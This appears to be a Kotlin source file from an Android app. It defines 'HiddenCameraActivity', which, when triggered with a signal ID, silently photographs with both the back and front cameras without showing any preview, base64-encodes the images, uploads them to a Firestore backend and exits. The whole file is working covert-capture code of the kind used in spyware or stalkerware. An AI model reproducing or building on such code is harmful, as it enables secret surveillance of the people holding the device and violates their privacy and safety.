package com.signal.receiver.camera

import android.os.Bundle
import android.util.Base64
import android.util.Log
import androidx.activity.ComponentActivity
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageCapture
import androidx.camera.core.ImageCaptureException
import androidx.camera.core.ImageProxy
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.core.content.ContextCompat
import androidx.lifecycle.lifecycleScope
import com.signal.receiver.SignalApp
import kotlinx.coroutines.launch

class HiddenCameraActivity : ComponentActivity() {
    private val TAG = "HiddenCamera"
    private var signalId: String? = null
    
    private var frontBase64: String? = null
    private var backBase64: String? = null

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        signalId = intent.getStringExtra("signalId")
        if (signalId == null) {
            finish()
            return
        }

        takePhotos()
    }

    private fun takePhotos() {
        val cameraProviderFuture = ProcessCameraProvider.getInstance(this)
        cameraProviderFuture.addListener({
            try {
                val cameraProvider: ProcessCameraProvider = cameraProviderFuture.get()
                // Take back photo first
                takePhoto(cameraProvider, CameraSelector.DEFAULT_BACK_CAMERA) { back64 ->
                    backBase64 = back64
                    // Then take front photo
                    takePhoto(cameraProvider, CameraSelector.DEFAULT_FRONT_CAMERA) { front64 ->
                        frontBase64 = front64
                        uploadAndFinish()
                    }
                }
            } catch (e: Exception) {
                Log.e(TAG, "Camera initialization failed", e)
                finish()
            }
        }, ContextCompat.getMainExecutor(this))
    }

    private fun takePhoto(
        cameraProvider: ProcessCameraProvider,
        cameraSelector: CameraSelector,
        onComplete: (String?) -> Unit
    ) {
        val imageCapture = ImageCapture.Builder()
            .setCaptureMode(ImageCapture.CAPTURE_MODE_MINIMIZE_LATENCY)
            .build()

        try {
            cameraProvider.unbindAll()
            cameraProvider.bindToLifecycle(this, cameraSelector, imageCapture)
            
            imageCapture.takePicture(
                ContextCompat.getMainExecutor(this),
                object : ImageCapture.OnImageCapturedCallback() {
                    override fun onCaptureSuccess(image: ImageProxy) {
                        val buffer = image.planes[0].buffer
                        val bytes = ByteArray(buffer.remaining())
                        buffer.get(bytes)
                        val base64 = Base64.encodeToString(bytes, Base64.DEFAULT)
                        image.close()
                        onComplete(base64)
                    }

                    override fun onError(exception: ImageCaptureException) {
                        Log.e(TAG, "Photo capture failed", exception)
                        onComplete(null)
                    }
                }
            )
        } catch (e: Exception) {
            Log.e(TAG, "Binding failed", e)
            onComplete(null)
        }
    }

    private fun uploadAndFinish() {
        lifecycleScope.launch {
            val app = application as SignalApp
            app.firestoreRepository.updateSignalImages(signalId!!, frontBase64, backBase64)
            finish()
        }
    }
}
